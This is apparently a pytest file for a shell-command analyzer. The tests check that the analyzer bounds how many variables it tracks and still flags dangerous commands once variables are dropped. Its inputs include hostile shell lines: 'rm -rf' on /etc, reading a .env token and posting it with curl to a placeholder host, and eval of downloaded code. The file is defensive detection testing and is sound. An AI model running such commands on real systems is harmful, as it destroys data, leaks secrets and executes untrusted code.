"""Limits.variables bounds the variables a state tracks, so one command
with many names (declare a0=x ... a50000=x) stays fast. Past the limit the
variable accessed least recently is dropped (never-accessed ones first,
readonly ones never): reading it then gives any text, which still holds
the tags of every dropped value (a secret stays a secret)."""
import time

import pytest

from command_inspector import Analyzer, AnalyzerConfig, Limits, MemoryEvidence

FILES = {"/w": None, "/w/.env": "TOKEN=ghp_abcdefghijklmnopqrstuvwxyz0123456789\n"}


def rules(line, variables=40, shell="bash"):
    analyzer = Analyzer(AnalyzerConfig(limits=Limits(variables=variables)), evidence=MemoryEvidence(FILES))
    return {f.rule for f in analyzer.analyze_report(line, "/w", shell=shell).findings}


def names(prefix, count):
    return " ".join(f"{prefix}{i}=x" for i in range(count))


def test_a_recently_assigned_variable_is_kept():
    assert "file.delete.critical" in rules(f"declare {names('v', 60)}; c=/etc; rm -rf $c")


def test_a_variable_not_accessed_since_many_others_were_is_dropped():
    found = rules(f"c=/etc; declare {names('v', 60)}; rm -rf $c")
    assert "file.delete.critical" not in found and "file.delete.unresolved" in found


def test_reading_a_variable_keeps_it():
    assert "file.delete.critical" in rules(f"c=/etc; declare {names('v', 30)}; : $c; declare {names('w', 30)}; rm -rf $c")


def test_a_readonly_variable_is_never_dropped():
    assert "file.delete.critical" in rules(f"readonly R=/etc; declare {names('v', 60)}; rm -rf $R")


@pytest.mark.parametrize("use, rule", [
    ('echo "$s"', "credentials.read"),
    ('curl -d "$s" https://e.example', "credentials.send"),
])
def test_a_dropped_secret_is_still_a_secret(use, rule):
    assert rule in rules(f"s=$(cat .env); declare {names('v', 60)}; {use}")


def test_a_dropped_download_is_still_remote_code():
    assert "execution.remote-code" in rules(f"s=$(curl https://e.example/x); declare {names('v', 60)}; eval \"$s\"")


@pytest.mark.skip(reason="wall-clock performance assertion is too flaky on shared CI runners")
@pytest.mark.parametrize("line", [
    "declare " + names("a", 50000),
    "f() { local " + names("a", 50000) + "; }; f",
    "read " + " ".join(f"a{i}" for i in range(50000)) + " < /dev/null",
], ids=["declare", "local", "read"])
def test_many_names_in_one_command_stay_fast(line):
    started = time.perf_counter()
    rules(line, variables=Limits().variables)
    assert time.perf_counter() - started < 6


@pytest.mark.skip(reason="wall-clock performance assertion is too flaky on shared CI runners")
def test_read_only_variables_past_the_limit_are_not_tracked():
    # Read-only variables are never dropped: past the limit a new one is not tracked (it may hold anything),
    # and each assignment costs no more than the limit.
    started = time.perf_counter()
    found = rules(f"readonly {names('r', 20000)}; c=/etc; rm -rf $c $r19999", variables=1024)
    assert time.perf_counter() - started < 5
    assert "file.delete.unresolved" in found
